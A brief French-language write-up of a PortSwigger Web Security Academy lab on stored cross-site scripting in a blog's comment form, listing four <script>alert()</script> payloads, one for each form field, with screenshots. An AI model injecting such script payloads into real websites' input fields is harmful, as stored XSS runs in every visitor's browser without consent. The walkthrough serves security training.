---
icon: code
---

# XSS stocké (contexte HTML sans encodage)

### Stored XSS into HTML context with nothing encoded

{% embed url="https://portswigger.net/web-security/cross-site-scripting/stored/lab-html-context-nothing-encoded" %}

Il s'agit d'une vulnérabilité de type cross-site scripting stocké dans la fonctionnalité des commentaires d'un blog. Les données saisies dans le formulaire de commentaire sont insérées dans le HTML sans être encodées.

#### Objectif du laboratoire

Soumettre un commentaire qui exécute `alert()` lorsque la page du billet est affichée (résoudre le lab en provoquant l'alerte côté visiteur).

```javascript
<script>alert("comments")</script>
<script>alert("name")</script>
<script>alert("email")</script>
<script>alert("website")</script>
```

<figure><img src="../../.gitbook/assets/{245558FD-619C-425F-B299-038D4AEB2783}.png" alt=""><figcaption></figcaption></figure>

Le formulaire de commentaire est vulnérable (les champs envoyés sont insérés dans le HTML sans encodage).

<figure><img src="../../.gitbook/assets/{2F6F01C9-E40E-4B47-890B-C873C563CA47}.png" alt=""><figcaption></figcaption></figure>
